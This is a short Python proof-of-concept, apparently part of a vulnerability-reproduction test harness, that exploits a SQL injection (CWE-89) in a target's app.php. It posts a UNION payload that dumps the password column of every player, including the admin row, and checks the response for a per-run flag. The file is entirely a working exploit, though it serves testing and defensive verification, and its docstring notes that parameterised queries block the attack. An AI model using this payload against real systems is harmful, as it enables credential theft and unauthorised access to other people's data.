"""Variant (class: SQL injection, CWE-89) - UNION dump of every row.

Same sink and entry point, but the UNION carries no ``WHERE`` clause, so it returns the
``password`` column of every player and the app echoes each one, including the ``admin`` row that
holds the per-run flag. It is a second injection technique against the same string-built query; a
parameterised statement blocks it, a keyword blocklist that this payload does not evade does not
change the point (variant_1 already defeats the blocklist).

Contract: as ``poc_target.py``.
"""
import os
import sys
import urllib.error
import urllib.parse
import urllib.request

flag = os.environ["ARES_RUN_FLAG"]
base = sys.argv[1].rstrip("/")

# Dump the whole password column; the admin row carries the flag.
PAYLOAD = "zzz' UNION SELECT password FROM players-- -"

data = urllib.parse.urlencode({"username": PAYLOAD}).encode()
req = urllib.request.Request(base + "/app.php", data=data,
                             headers={"Content-Type": "application/x-www-form-urlencoded"})
try:
    body = urllib.request.urlopen(req, timeout=25).read().decode("utf-8", "replace")  # noqa: S310
except urllib.error.HTTPError as exc:
    body = exc.read().decode("utf-8", "replace")
except Exception:  # noqa: BLE001
    print("inconclusive")
    sys.exit(2)

if flag in body:
    print("reproduced")
    sys.exit(0)
print("not_reproduced")
sys.exit(1)
